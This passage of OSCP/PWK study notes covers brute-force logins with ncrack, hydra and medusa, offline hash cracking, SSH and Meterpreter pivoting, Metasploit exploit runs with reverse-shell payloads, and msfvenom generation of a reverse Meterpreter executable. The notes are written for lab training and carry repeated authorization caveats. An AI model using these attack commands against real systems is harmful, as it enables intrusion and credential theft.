```bash
ncrack -v -f --user 'Administrator' -P '/tmp/candidates.txt' rdp://192.0.2.10,CL=1
```

Replace the reserved documentation IP and example file with authorized lab values. `-f` stops after a valid credential; `CL=1` caps concurrent connections at one, not the total attempts. Do not run without known lockout limits.


<a id="pwk-106"></a>
### PWK-106 — Hydra — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-106 #oscp/bok/password-attacks #oscp/hydra [Summary commands](106%20-%20Hydra%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Authorized lab only; Hydra permission is not established by the course.** Use a small approved list and one task to reduce load; check service lockout policy first.

```bash
hydra -l 'admin' -P '/tmp/candidates.txt' -t 1 -v 192.0.2.10 ftp
```

The reserved IP, username, and file are examples to replace in an authorized lab. The course demo uses 16 parallel tasks; this note uses one task as a safer bounded example, not as a claim about the exact screenshot command. A match applies only to this FTP service/account.


<a id="pwk-107"></a>
### PWK-107 — Password Hashes — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-107 #oscp/bok/password-attacks #oscp/password-hashes [Summary commands](107%20-%20Password%20Hashes%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip shows no executable command. For an authorized hash file, continue to the Password Attacks study sheet for a separately labeled `hashid`/John workflow; do not upload real hashes to public lookup sites.


<a id="pwk-108"></a>
### PWK-108 — Cracking Hashes — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-108 #oscp/bok/password-attacks #oscp/cracking-hashes [Summary commands](108%20-%20Cracking%20Hashes%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 108 shows no command. These supplemental commands demonstrate the separate local workflow for a known authorized NTLM hash file:

```bash
hashid -m -j ntlm.hash
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt ntlm.hash
john --show --format=NT ntlm.hash
```

`hashid` suggestions are not proof; `--format=NT` is appropriate only when source context confirms NTLM. Check that the wordlist exists and is uncompressed/readable. A parsed hash is not a cracked password.


<a id="pwk-109"></a>
### PWK-109 — LM and NTLM — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-109 #oscp/bok/password-attacks #oscp/lm-and-ntlm [Summary commands](109%20-%20LM%20and%20NTLM%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

No extraction command is shown. For an already authorized NTLM hash file, this supplemental offline example is:

```bash
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt ntlm.hash
john --show --format=NT ntlm.hash
```

Use `--format=NT` only when the artifact’s source/layout confirms NTLM. Check the wordlist path before running; cracking is a separate operation from collecting hashes.


<a id="pwk-134"></a>
### PWK-134 — Simulated Pentest — Targeted HTTP Authentication Testing

**Search tags:** #oscp/clip/pwk-134 #oscp/bok/password-attacks #oscp/bruteforce [Summary commands](134%20-%20Simulated%20Pentest%20%E2%80%94%20Targeted%20HTTP%20Authentication%20Testing.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
medusa -h 192.0.2.10 -u admin -P /tmp/mega-mangled -M http -n 81 -m DIR:/admin -t 1
```

`192.0.2.10` is a documentation address; replace it only with one authorized lab host. `-h` selects the host; `-u` the username; `-P` the candidate file; `-M http` the module; `-n 81` the port; `-m DIR:/admin` the path; `-t 1` keeps login concurrency to one. The source's `-T 30` controls concurrent hosts in current Medusa and is not 30 password attempts against one host. Verify installed module help and exam rules before use.


<a id="pwk-135"></a>
### PWK-135 — Simulated Pentest — Identify the CMS Password Hash Formula

**Search tags:** #oscp/clip/pwk-135 #oscp/bok/password-attacks #oscp/target-enumeration [Summary commands](135%20-%20Simulated%20Pentest%20%E2%80%94%20Identify%20the%20CMS%20Password%20Hash%20Formula.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Search the authorized CMS source tree, then inspect the password creation and verification code:

```bash
grep -rl "hash" ./cms/
```

`-r` searches subdirectories; `-l` prints matching filenames. The course finds `cms/includes/functions.admin.inc.php`; inspect `generatePwHash` and the verification routine. This search locates candidates but does not prove the algorithm. The course function uses SHA-1(password + salt) and appends a 10-character salt to the stored value.


<a id="pwk-136"></a>
### PWK-136 — Simulated Pentest — Crack Salted SHA-1 Hashes Offline

**Search tags:** #oscp/clip/pwk-136 #oscp/bok/password-attacks #oscp/cracking-hashes [Summary commands](136%20-%20Simulated%20Pentest%20%E2%80%94%20Crack%20Salted%20SHA-1%20Hashes%20Offline.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The course uses obsolete `oclHashcat-plus`; current Hashcat mode 110 matches the source-confirmed SHA-1(password + salt) construction. Prepare each authorized record as `digest:salt` (40 hex characters, colon, then the 10-character salt).

```bash
hashcat -m 110 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 110 --show hashes.txt
```

Decompress `rockyou.txt.gz` first if needed. Confirm the installed Hashcat version accepts this input format. `--show` lists saved matches; no match means only that this wordlist did not recover the password. The historical 1.2-billion-entry list and reported GPU speed are not a recommended default.


## Port Redirection and SSH Tunneling

**Exam area:** `#oscp/bok/port-redirection-and-ssh-tunneling`. Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

<a id="pwk-110"></a>
### PWK-110 — Port Redirection and Tunnelling — Map the Traffic Path

**Search tags:** #oscp/clip/pwk-110 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/port-redirection [Summary commands](110%20-%20Port%20Redirection%20and%20Tunnelling%20%E2%80%94%20Map%20the%20Traffic%20Path.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

No command is shown in this introduction. Use it to map the traffic path before selecting a specific setup: continue to [PWK 111 — Port Forwarding](111%20-%20Port%20Redirection%20and%20Tunnelling%20—%20Rinetd%20Port%20Forwarding.md) or [PWK 112 — SSH Tunnels](112%20-%20Port%20Redirection%20and%20Tunnelling%20—%20SSH%20Remote%20Forwarding.md) for their step-by-step examples.


<a id="pwk-111"></a>
### PWK-111 — Port Redirection and Tunnelling — Rinetd Port Forwarding

**Search tags:** #oscp/clip/pwk-111 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/port-forwarding [Summary commands](111%20-%20Port%20Redirection%20and%20Tunnelling%20%E2%80%94%20Rinetd%20Port%20Forwarding.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Install/configure the relay on the authorized proxy. On Kali/Debian with systemd, install Rinetd and edit its configuration:

```bash
sudo apt update
sudo apt install rinetd
sudoedit /etc/rinetd.conf
```

Add this line to `/etc/rinetd.conf` (documentation addresses; replace with authorized lab endpoints):

```text
192.0.2.10 80 192.0.2.20 3389
```

The fields are proxy bind address, listening TCP port, RDP destination, and destination port. Check the listener on the proxy:

```bash
sudo systemctl enable --now rinetd
sudo systemctl status rinetd --no-pager
ss -lnt
```

Then test the RDP application through the proxy:

```bash
xfreerdp /v:192.0.2.10:80
```

The documentation addresses are examples; substitute scoped lab values. `systemctl` commands apply to systemd-based Kali; if the installed package uses a different service name or init system, check `systemctl list-unit-files '*rinetd*'` and the package documentation. `ss` proves only that a local socket is listening. A successful RDP handshake is needed to verify the full relay path. Stop the relay when the lab is complete with `sudo systemctl stop rinetd`.


<a id="pwk-112"></a>
### PWK-112 — Port Redirection and Tunnelling — SSH Remote Forwarding

**Search tags:** #oscp/clip/pwk-112 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/ssh-tunnels [Summary commands](112%20-%20Port%20Redirection%20and%20Tunnelling%20%E2%80%94%20SSH%20Remote%20Forwarding.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Run on the internal host; key authentication/host key must already be trusted.
ssh -N -R 3390:127.0.0.1:3389 kali@192.0.2.10

# On the SSH server, verify its remote-forward listener.
ss -lnt | grep ':3390'

# From the SSH server, test the forwarded RDP service.
xfreerdp /v:127.0.0.1:3390
```

`192.0.2.10` is a documentation IP; replace with the authorized SSH server. The SSH command must run on the internal host whose local RDP service is being forwarded. The example assumes key authentication and an accepted host key; it contains no password. Keep the tunnel session open while testing.


<a id="pwk-113"></a>
### PWK-113 — Port Redirection and Tunnelling — SSH Dynamic Proxies

**Search tags:** #oscp/clip/pwk-113 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/dynamic-proxies [Summary commands](113%20-%20Port%20Redirection%20and%20Tunnelling%20%E2%80%94%20SSH%20Dynamic%20Proxies.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
ssh -N -D 127.0.0.1:8080 root@192.0.2.10
ss -lnt | grep ':8080'
```

`192.0.2.10` is a documentation address; replace it with the authorized SSH host and account. The video uses root login, but use the least-privileged authorized account. The course's short `ssh -D 8080` is incomplete without the SSH destination. The `ss` check verifies only the local listener.


<a id="pwk-114"></a>
### PWK-114 — Port Redirection and Tunnelling — Proxychains

**Search tags:** #oscp/clip/pwk-114 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/proxy-chains [Summary commands](114%20-%20Port%20Redirection%20and%20Tunnelling%20%E2%80%94%20Proxychains.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The following reproduces the lesson's **isolated lab** check. Its private range is not a target to reuse; replace it only with a small, explicitly authorized range. Proxychains/Nmap combination is not an exam-permission claim.

```bash
proxychains nmap -p 3389 -sT -Pn 192.0.2.15-22 --open
proxychains rdesktop 192.0.2.16
```

The first command checks only TCP/3389 using a connect scan and skips host discovery. The second tests RDP through the proxy; it may prompt for credentials. Do not use an RDP client to test a different host than the one reported open.


<a id="pwk-142"></a>
### PWK-142 — Simulated Pentest — Meterpreter Route and SMB Forwarding

**Search tags:** #oscp/clip/pwk-142 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/tunneling-in [Summary commands](142%20-%20Simulated%20Pentest%20%E2%80%94%20Meterpreter%20Route%20and%20SMB%20Forwarding.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

☠️ **Isolated lab only — prohibited in the OSCP exam.** The commands below reproduce the video topology. They use the lab's private subnet/host and session ID; adjust only inside a controlled authorized lab. The decrypted password is deliberately not reproduced.

```text
meterpreter > background
msf > route add 192.0.2.9 192.0.2.21 1
msf > sessions -i 1
meterpreter > portfwd add -l 445 -p 445 -r 192.0.2.12
```

From Kali, connect Winexe to the forwarded local port using the authorized lab credential:

```bash
winexe -U 'Administrator%LAB_PASSWORD' //127.0.0.1 "cmd"
```

`192.0.2.9/24` is the routed internal network, `192.0.2.12` is the Windows SMB host, and `1` is the course session ID. `-l 445` opens Kali's local port, `-p 445` selects the remote SMB port, and `-r` selects the internal host. Use the lab password only in the controlled lab; never use this Metasploit pivot workflow in the OSCP exam. See PWK-142 transcript and the [current exam boundary](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide).


<a id="pwk-144"></a>
### PWK-144 — Simulated Pentest — RDP Through a Meterpreter Port Forward

**Search tags:** #oscp/clip/pwk-144 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/getting-interactive [Summary commands](144%20-%20Simulated%20Pentest%20%E2%80%94%20RDP%20Through%20a%20Meterpreter%20Port%20Forward.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

☠️ **Isolated lab only — prohibited in the OSCP exam.** This reproduces the video’s Meterpreter pivot using its private lab host/session; the password is intentionally omitted.

```text
msf > sessions -i 1
meterpreter > portfwd add -l 3389 -p 3389 -r 192.0.2.12
```

Then, on Kali, connect the RDP client to the local forwarded port and enter the authorized lab password at its prompt:

```bash
rdesktop 127.0.0.1 -u mike -d megacorpone -g 1024x680
```

`-l 3389` is the Kali listen port, `-p 3389` the target RDP port, and `-r 192.0.2.12` the internal host. The successful login was a domain-user session; it did not establish local admin rights. See the PWK-144 transcript and [current exam boundary](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide).


<a id="pwk-147"></a>
### PWK-147 — Simulated Pentest — Domain-Controller RDP and Pivot Restriction

**Search tags:** #oscp/clip/pwk-147 #oscp/bok/port-redirection-and-ssh-tunneling #oscp/domain-admin [Summary commands](147%20-%20Simulated%20Pentest%20%E2%80%94%20Domain-Controller%20RDP%20and%20Pivot%20Restriction.md#commands) · Detailed lesson

**BOK alignment:** Partial support. The Meterpreter pivot clips are lab-only; the current Exam Guide prohibits Metasploit pivoting.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

☠️ **Isolated lab only — prohibited in the OSCP exam.** This reproduces the video topology; the memory-derived password is intentionally omitted.

```text
msf > sessions -i 1
meterpreter > portfwd add -l 3390 -p 3389 -r 192.0.2.11
```

On Kali, connect to the forwarded local port and enter the authorized lab password interactively:

```bash
rdesktop 127.0.0.1:3390 -u Administrator -d megacorpone
```

The course host is `192.0.2.11`; `-l 3390` is local listening port and `-p 3389` the remote RDP service. Do not place the password in command arguments/history. The pivot remains prohibited in the exam. See the PWK-147 transcript and [current exam guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide).


## The Metasploit Framework

**Exam area:** `#oscp/bok/metasploit-framework`. Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

<a id="pwk-115"></a>
### PWK-115 — Metasploit Framework — Console and Core Components

**Search tags:** #oscp/clip/pwk-115 #oscp/bok/metasploit-framework #oscp/metasploit [Summary commands](115%20-%20Metasploit%20Framework%20%E2%80%94%20Console%20and%20Core%20Components.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
msfconsole
```

At the `msf6` prompt, these are read-only orientation commands:

```text
help
version
db_status
```

`db_status` is useful only when database-backed features are needed. The clip shows `help`; `version` and `db_status` are practical checks. Do not run a module until target scope and the current exam restriction are confirmed. Starting the database is version-specific; use Kali's installed service guidance rather than copying the clip's 2013 init scripts.


<a id="pwk-116"></a>
### PWK-116 — Metasploit Framework — Auxiliary Modules

**Search tags:** #oscp/clip/pwk-116 #oscp/bok/metasploit-framework #oscp/auxiliary-modules [Summary commands](116%20-%20Metasploit%20Framework%20%E2%80%94%20Auxiliary%20Modules.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Start the console, then inspect the auxiliary catalog and a specific candidate. The video itself shows `show auxiliary`; `search` and `info` are practical follow-up commands.

```text
msfconsole
show auxiliary
search snmp
info auxiliary/scanner/snmp/snmp_enum
```

Do not run a module until you have confirmed its behavior, inputs, target scope, and exam permission.


<a id="pwk-117"></a>
### PWK-117 — Metasploit Framework — SNMP Enumeration

**Search tags:** #oscp/clip/pwk-117 #oscp/bok/metasploit-framework #oscp/snmp-modules [Summary commands](117%20-%20Metasploit%20Framework%20%E2%80%94%20SNMP%20Enumeration.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Single-host lab example; verify module options and exam rules before running.** The course uses a range and ten threads; this uses one documentation address and one worker.

```text
search snmp
use auxiliary/scanner/snmp/snmp_enum
info auxiliary/scanner/snmp/snmp_enum
show options
set RHOSTS 192.0.2.10
set THREADS 1
show options
run
```

`192.0.2.10` is a documentation address; replace it with one authorized lab host. `run` sends network requests. Check the module's actual community/version behavior first. A response can reveal SNMP system details; no response does not prove SNMP is absent. Metasploit use remains subject to the current exam guide.


<a id="pwk-118"></a>
### PWK-118 — Metasploit Framework — SMB Enumeration and Global Options

**Search tags:** #oscp/clip/pwk-118 #oscp/bok/metasploit-framework #oscp/smb-modules [Summary commands](118%20-%20Metasploit%20Framework%20%E2%80%94%20SMB%20Enumeration%20and%20Global%20Options.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Single-host lab example:** the course scans a range using multiple threads; this uses one documentation address and one worker. It is not a claim that Metasploit is permitted against an exam target.

```text
use auxiliary/scanner/smb/smb_version
show options
set RHOSTS 192.0.2.10
set THREADS 1
show options
run
```

`192.0.2.10` is a documentation address; substitute one authorized lab host. Expected output is SMB service/version or OS details if the service responds. Confirm the current Exam Guide before any Metasploit run.

The clip demonstrates global persistence. If you set global values in a lab, remove them when finished:

```text
unsetg RHOSTS
unsetg THREADS
show options
```

Check each following module's options before running; global target settings can otherwise carry to an unintended host.


<a id="pwk-119"></a>
### PWK-119 — Metasploit Framework — WebDAV Scanner and Inherited Scope

**Search tags:** #oscp/clip/pwk-119 #oscp/bok/metasploit-framework #oscp/webdav-modules [Summary commands](119%20-%20Metasploit%20Framework%20%E2%80%94%20WebDAV%20Scanner%20and%20Inherited%20Scope.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Single-host lab workflow:** the clip inherits a 55-host range from earlier lessons. This example explicitly resets the target to one documentation address; confirm the installed module options and exam rules before `run`.

```text
use auxiliary/scanner/http/webdav_scanner
show options
set RHOSTS 192.0.2.10
show options
run
```

`192.0.2.10` is a documentation address; replace it with one authorized lab host. Check for inherited values before execution. A WebDAV response identifies service behavior, not directory write permission.


<a id="pwk-120"></a>
### PWK-120 — Metasploit Framework — Database Workspaces and Scan Results

**Search tags:** #oscp/clip/pwk-120 #oscp/bok/metasploit-framework #oscp/database-services [Summary commands](120%20-%20Metasploit%20Framework%20%E2%80%94%20Database%20Workspaces%20and%20Scan%20Results.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Run these commands at the Metasploit prompt in an authorized lab. The course scans a range; the example uses one documentation address. `db_nmap` still sends a network scan and is not permission to use Metasploit on an exam target.

```text
db_status
workspace
hosts
db_nmap 192.0.2.10 --top-ports 20
services -p 443
```

`192.0.2.10` is a documentation address. Confirm the active workspace before scanning and querying; the service query reflects imported records only.


<a id="pwk-121"></a>
### PWK-121 — Metasploit Framework — Match an Exploit and Configure a Payload

**Search tags:** #oscp/clip/pwk-121 #oscp/bok/metasploit-framework #oscp/exploits [Summary commands](121%20-%20Metasploit%20Framework%20%E2%80%94%20Match%20an%20Exploit%20and%20Configure%20a%20Payload.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Isolated vulnerable lab only; do not run against real systems.** The commands reproduce the clip's module/payload flow with documentation IP values. They are not an exam-permission claim; confirm current rules before using any Metasploit module.

```text
search pop3
use exploit/windows/pop3/seattlelab_pass
info
set PAYLOAD windows/shell/reverse_tcp
set RHOSTS 192.0.2.20
set LHOST 192.0.2.10
set LPORT 443
show options
run
```

`192.0.2.20` represents the isolated vulnerable lab target and `192.0.2.10` the lab callback host; replace only with controlled lab addresses. Confirm the target can route back to the callback host and that TCP/443 is available. On the resulting session, verify identity before treating exploitation as successful.


<a id="pwk-122"></a>
### PWK-122 — Metasploit Framework — Staged and Single Payloads

**Search tags:** #oscp/clip/pwk-122 #oscp/bok/metasploit-framework #oscp/payloads [Summary commands](122%20-%20Metasploit%20Framework%20%E2%80%94%20Staged%20and%20Single%20Payloads.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

No payload is executed in this concept clip. In an authorized lab module, inspect available payloads and compare staged vs single names before choosing one:

```text
show payloads
set PAYLOAD windows/shell/reverse_tcp
show options
```

The payload shown is a staged reverse shell example from the course context, not a recommendation for an exam target. Inspect the module's supported payloads and use only what current rules permit.


<a id="pwk-123"></a>
### PWK-123 — Metasploit Framework — Meterpreter Session Enumeration

**Search tags:** #oscp/clip/pwk-123 #oscp/bok/metasploit-framework #oscp/meterpreter [Summary commands](123%20-%20Metasploit%20Framework%20%E2%80%94%20Meterpreter%20Session%20Enumeration.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Lab-only Meterpreter session checks:**

```text
sysinfo
getuid
search -f *pass*.txt
```

The search reproduces the course's filename pattern; use only on an authorized lab session because filenames may expose sensitive material. The exploit/payload and session remain subject to current exam restrictions. These commands prove only the details they return.


<a id="pwk-124"></a>
### PWK-124 — Metasploit Framework — Meterpreter File Transfer and Shell

**Search tags:** #oscp/clip/pwk-124 #oscp/bok/metasploit-framework #oscp/meterpreter-in-action [Summary commands](124%20-%20Metasploit%20Framework%20%E2%80%94%20Meterpreter%20File%20Transfer%20and%20Shell.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Isolated lab examples only:** these reproduce the lesson's utility upload and calculator download. Use them only against the controlled Windows lab host.

```text
upload /usr/share/windows-binaries/nc.exe C:\\Users\\Offsec\\nc.exe
download C:\\Windows\\system32\\calc.exe /tmp/calc.exe
shell
```

Check the session target and authorization before copying. Verify the `uploaded`/`downloaded` completion lines and resulting file paths. `shell` opens a Windows command prompt; `exit` returns to Meterpreter while its session remains open. Current guide restrictions apply.


<a id="pwk-125"></a>
### PWK-125 — Metasploit Framework — Payload Transports and Callback Behavior

**Search tags:** #oscp/clip/pwk-125 #oscp/bok/metasploit-framework #oscp/additional-payloads [Summary commands](125%20-%20Metasploit%20Framework%20%E2%80%94%20Payload%20Transports%20and%20Callback%20Behavior.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip is conceptual and generates no payload. In an authorized lab, inspect a candidate and its requirements before selecting it:

```text
info windows/meterpreter/reverse_https
```

This example payload name does not prove suitability for a given exploit. HTTPS transport does not guarantee that monitoring or egress controls will allow the connection.


<a id="pwk-126"></a>
### PWK-126 — Metasploit Framework — Generate a Windows PE Payload

**Search tags:** #oscp/clip/pwk-126 #oscp/bok/metasploit-framework #oscp/binary-payloads [Summary commands](126%20-%20Metasploit%20Framework%20%E2%80%94%20Generate%20a%20Windows%20PE%20Payload.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Controlled-lab example.** `msfvenom` is allowed under the current guide's stated limits; this Meterpreter payload is for one chosen target only.

```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=192.0.2.10 LPORT=443 -f exe --platform windows -a x86 -o /tmp/reverse_meterpreter_https.exe
file /tmp/reverse_meterpreter_https.exe
sha256sum /tmp/reverse_meterpreter_https.exe
```

`192.0.2.10` is a documentation address; substitute a callback IP on the isolated lab network. `-p` selects the payload; `LHOST`/`LPORT` set callback; `-f exe`, `--platform windows`, and `-a x86` set output/platform/architecture; `-o` writes the file. The file type and hash do not prove a session.


<a id="pwk-127"></a>
### PWK-127 — Metasploit Framework — Configure the Multi-Handler

**Search tags:** #oscp/clip/pwk-127 #oscp/bok/metasploit-framework #oscp/multihandler [Summary commands](127%20-%20Metasploit%20Framework%20%E2%80%94%20Configure%20the%20Multi-Handler.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Controlled-lab listener; match it to the PWK-126 artifact.** The current guide permits the multi-handler under its stated exception, while Meterpreter remains limited to one chosen target.

```text
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 192.0.2.10
set LPORT 443
show options
run
```

`192.0.2.10` is a documentation address; replace it with the callback interface used when generating the lab payload. `PAYLOAD`, `LHOST`, and `LPORT` must match exactly. A session appears only if the authorized lab payload connects.


<a id="pwk-128"></a>
### PWK-128 — Metasploit Framework — Port a Verified Exploit to a Module

**Search tags:** #oscp/clip/pwk-128 #oscp/bok/metasploit-framework #oscp/porting-exploits [Summary commands](128%20-%20Metasploit%20Framework%20%E2%80%94%20Port%20a%20Verified%20Exploit%20to%20a%20Module.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The video creates a user module directory, copies an existing module as a Ruby-structure template, edits it to match the verified Python exploit, then loads and tests it. Keep the module outside the packaged tree. Create the lesson's local module file first; `nano` opens it for the Ruby edits described below:

```bash
mkdir -p ~/.msf4/modules/exploits/windows/misc
nano ~/.msf4/modules/exploits/windows/misc/offset_server.rb
```

In the module, preserve the verified service protocol and target-specific buffer; the course server uses TCP/5555, about 800 bytes of shellcode space, a 14-byte protocol prefix, its measured return address/stack adjustment, and 400 trailing bytes. Those values are specific to the retired lab service. Do not transfer its return address or buffer to another target.

After saving the module, run this console sequence against only the matching isolated Offset Server. `192.0.2.20` is the lab target and `192.0.2.10` is the callback host; replace them with the actual isolated-lab addresses:

```text
msfconsole
reload_all
search type:exploit name:offset_server
use exploit/windows/misc/offset_server
info
set PAYLOAD windows/meterpreter/reverse_tcp
set RHOSTS 192.0.2.20
set RPORT 5555
set LHOST 192.0.2.10
set LPORT 4444
show options
run
```

The module search path follows the directory/file created above. `reload_all` makes Metasploit rescan user modules; `show options` confirms target and callback settings before `run`. These payload/module commands are isolated-lab reproduction only, not exam instructions.


<a id="pwk-129"></a>
### PWK-129 — Metasploit Framework — Windows Session Privileges and UAC

**Search tags:** #oscp/clip/pwk-129 #oscp/bok/metasploit-framework #oscp/post-exploitation [Summary commands](129%20-%20Metasploit%20Framework%20%E2%80%94%20Windows%20Session%20Privileges%20and%20UAC.md#commands) · Detailed lesson

**BOK alignment:** Supporting framework practice. Current exam use is limited to one chosen target; pivoting is prohibited.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The safe Meterpreter checks shown in this lesson are:

```text
sessions -l
getuid
getprivs
```

Run `getuid` and `getprivs` inside the selected session. They identify the current account/token context; they do not elevate privileges. The UAC bypass and hash-dumping commands are omitted because the useful exam lesson is to verify privilege prerequisites and follow current tool rules.


## Antivirus Evasion

**Exam area:** `#oscp/bok/antivirus-evasion`. Supporting conceptual material; historical evasion steps are not exam instructions.

<a id="pwk-130"></a>
